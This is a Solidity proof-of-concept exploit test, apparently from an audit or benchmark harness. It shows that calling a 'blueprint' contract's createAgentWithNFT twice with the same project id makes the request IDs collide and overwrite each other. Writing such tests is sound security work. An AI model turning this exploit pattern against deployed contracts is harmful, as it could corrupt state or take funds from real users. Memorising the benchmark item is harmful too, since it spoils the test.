// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_185_L12_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
        blueprint.setNFTContractAddress(address(nft));

        bytes32 pid = keccak256("collision-project");
        string memory proposal = "proposal";
        string memory url = "https://example.com";

        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createAgentWithNFT(pid, proposal, address(0), url, 1);

        bool ok2;
        bytes32 req2;
        try blueprint.createAgentWithNFT(pid, proposal, address(0), url, 2) returns (bytes32 r) {
            ok2 = true;
            req2 = r;
        } catch {}
        vm.stopPrank();

        assertTrue(ok2, "second createAgentWithNFT reverted; no requestID collision/overwrite");
        assertEq(req1, req2, "requestID did not collide");
    }
}
